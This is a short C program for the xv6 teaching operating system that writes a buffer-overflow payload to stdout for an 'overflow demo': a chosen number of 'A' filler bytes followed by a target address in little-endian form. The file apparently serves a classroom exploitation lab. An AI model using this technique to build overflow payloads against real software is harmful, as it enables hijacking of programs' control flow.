// mkpayload: writes an exploit payload for the overflow demo to stdout:
// <offset> filler bytes ('A'), then <address> as 8 little-endian bytes.
//
//   $ mkpayload 24 0x1a > p

#include "kernel/types.h"
#include "user/user.h"

static uint64
parsehex(char *s)
{
  uint64 v = 0;

  if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X'))
    s += 2;
  for (; *s; s++) {
    if (*s >= '0' && *s <= '9')
      v = v * 16 + (*s - '0');
    else if (*s >= 'a' && *s <= 'f')
      v = v * 16 + (*s - 'a' + 10);
    else if (*s >= 'A' && *s <= 'F')
      v = v * 16 + (*s - 'A' + 10);
    else
      break;
  }
  return v;
}

int
main(int argc, char *argv[])
{
  char buf[128];
  int off, i;
  uint64 addr;

  if (argc != 3) {
    fprintf(2, "usage: mkpayload offset hexaddr\n");
    exit(1);
  }
  off = atoi(argv[1]);
  addr = parsehex(argv[2]);
  if (off < 0 || off + 8 > sizeof(buf)) {
    fprintf(2, "mkpayload: offset out of range\n");
    exit(1);
  }
  memset(buf, 'A', off);
  for (i = 0; i < 8; i++)
    buf[off + i] = (addr >> (8 * i)) & 0xff;
  write(1, buf, off + 8);
  exit(0);
}
